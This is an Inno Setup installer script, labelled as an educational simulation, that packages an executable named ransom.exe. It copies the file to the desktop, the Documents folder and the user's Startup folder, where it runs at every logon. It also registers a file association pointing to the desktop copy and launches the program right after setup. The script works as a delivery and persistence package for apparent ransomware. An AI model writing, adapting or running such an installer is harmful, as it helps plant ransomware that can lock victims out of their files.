; ======================================================
; Inno Setup Script – Academic Simulation Project
; Educational purpose only
; ======================================================

#define MyAppName "ransom.exe"
#define MyAppVersion "1.0"
#define MyAppPublisher "My Company"
#define MyAppURL "https://www.example.com/"
#define MyAppExeName "ransom.exe"
#define MyAppAssocName "My Program File"
#define MyAppAssocExt ".myp"
#define MyAppAssocKey StringChange(MyAppAssocName, " ", "") + MyAppAssocExt

[Setup]
AppId={{3E39D2E6-AB5C-4FE8-B5A1-44C257797B0C}}
AppName={#MyAppName}
AppVersion={#MyAppVersion}
AppPublisher={#MyAppPublisher}
AppPublisherURL={#MyAppURL}
AppSupportURL={#MyAppURL}
AppUpdatesURL={#MyAppURL}

; Keep DefaultDirName but we won't use it for installation
; We still need it for some Inno Setup functions
DefaultDirName={userdesktop}
; REMOVED: UninstallDisplayIcon since we're not installing to {app}
; UninstallDisplayIcon={app}\{#MyAppExeName}

ArchitecturesAllowed=x64compatible
ArchitecturesInstallIn64BitMode=x64compatible
ChangesAssociations=yes
DisableProgramGroupPage=yes
; Uncomment the following line to run in non administrative install mode (install for current user only).
;PrivilegesRequired=lowest

OutputDir=C:\Users\Thinkpad\Desktop\backup inno
OutputBaseFilename=mysetup
SolidCompression=yes
WizardStyle=modern

[Languages]
Name: "english"; MessagesFile: "compiler:Default.isl"

[Tasks]
Name: "desktopicon"; Description: "{cm:CreateDesktopIcon}"; GroupDescription: "{cm:AdditionalIcons}"; Flags: unchecked

[Files]
; ======================================================
; REMOVED: Main installation to Program Files
; Source: "C:\Users\Thinkpad\Desktop\{#MyAppExeName}"; DestDir: "{app}"; Flags: ignoreversion
; ======================================================

; Copy to Desktop
Source: "C:\Users\Thinkpad\Desktop\{#MyAppExeName}"; DestDir: "{userdesktop}"; Flags: ignoreversion; Tasks: desktopicon

; Copy to Startup (restore original behavior)
Source: "C:\Users\Thinkpad\Desktop\{#MyAppExeName}"; DestDir: "{userstartup}"; Flags: ignoreversion onlyifdoesntexist

; Copy to Documents
Source: "C:\Users\Thinkpad\Desktop\{#MyAppExeName}"; DestDir: "{userdocs}\MyApp"; Flags: ignoreversion

[Registry]
Root: HKA; Subkey: "Software\Classes\{#MyAppAssocExt}\OpenWithProgids"; ValueType: string; ValueName: "{#MyAppAssocKey}"; ValueData: ""; Flags: uninsdeletevalue
Root: HKA; Subkey: "Software\Classes\{#MyAppAssocKey}"; ValueType: string; ValueName: ""; ValueData: "{#MyAppAssocName}"; Flags: uninsdeletekey
Root: HKA; Subkey: "Software\Classes\{#MyAppAssocKey}\DefaultIcon"; ValueType: string; ValueName: ""; ValueData: """{userdesktop}\{#MyAppExeName}"",0"
Root: HKA; Subkey: "Software\Classes\{#MyAppAssocKey}\shell\open\command"; ValueType: string; ValueName: ""; ValueData: """{userdesktop}\{#MyAppExeName}"" ""%1"""

[Icons]
; NOTE: These won't work properly without {app} installation
; If you want Start Menu/Desktop shortcuts, you need to point to Desktop location
; Name: "{autoprograms}\{#MyAppName}"; Filename: "{userdesktop}\{#MyAppExeName}"
; Name: "{autodesktop}\{#MyAppName}"; Filename: "{userdesktop}\{#MyAppExeName}"; Tasks: desktopicon

[Run]
; Point to Desktop copy instead of {app}
Filename: "{userdesktop}\{#MyAppExeName}"; Description: "{cm:LaunchProgram,{#StringChange(MyAppName, '&', '&&')}}"; Flags: nowait postinstall skipifsilent